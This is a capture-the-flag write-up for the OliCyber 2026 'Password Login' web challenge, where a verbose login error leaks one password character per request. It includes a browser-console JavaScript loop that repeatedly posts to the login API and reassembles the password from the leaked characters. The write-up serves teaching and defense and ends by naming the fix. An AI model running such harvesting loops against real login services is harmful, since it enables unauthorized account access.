# Password Login

| | |
|---|---|
| **Section** | OliCyber 2026 Competizione Nazionale |
| **Category** | web |
| **Solves** | 27 |

## Overview

The challenge is a single admin login page. The form sends the password as JSON to `/api/login`, and the page only shows two possible results: `You got it!` or `Wrong password :(`. The JavaScript handling the response does not print the error message, it only checks whether the field `error` exists:

```js
const data = await res.json();
if ('error' in data) {
    loose();
    return;
}

win();
```

That makes the page look like a normal boolean oracle. The response body, however, is much more talkative. Opening the request in the browser's DevTools shows errors like this:

```json
{"error":"password[29] != '3'"}
```

The message means that the character at index `29` should be `'3'`. The index changes on every request: sending the same wrong password again gives a different position.

```text
password[36] != 'd'
password[31] != 's'
password[43] != 'c'
```

So the server is leaking one random character of the correct password at a time. No proxy is needed: the response is already visible in the Network tab, and the same request can be repeated directly from the console.

## Solve

A good first step is to submit any password and look at the response in DevTools:

1. Open the page and press `F12`.
2. Go to the **Network** tab.
3. Submit a wrong password.
4. Click the `login` request and open **Response** or **Preview**.

The interesting part is the `error` string, not the message shown by the page. Repeating the request confirms that the index is random.

Instead of copying characters by hand, the same request can be looped in the browser console. The indices observed go from `0` to `49`, so the password is 50 characters long and the loop stops when all positions have been found:

```js
const found = {};

for (let i = 0; i < 1000 && Object.keys(found).length < 50; i++) {
  const res = await fetch('/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ password: 'x' })
  });

  const data = await res.json();
  const match = data.error?.match(/password\[(\d+)\] != '(.)'/);
  if (match) found[match[1]] = match[2];
}

console.log(
  Object.entries(found)
    .sort((a, b) => a[0] - b[0])
    .map(([, char]) => char)
    .join('')
);
```

The loop sends only a fixed wrong password. It does not need to know the correct one: every failed attempt reveals another random `index -> character` pair. After a few hundred requests, which is enough to hit all 50 positions, the collected characters are sorted by index and joined.

The result is the password, which is also the flag.

Entering it in the form shows `You got it!`. The API also returns an empty object with status `200`:

```json
{}
```

The vulnerability is an information leak in the error message. A login endpoint should return the same generic error for every wrong password; here it returns the index and the expected character, so the password can be reconstructed one position at a time.
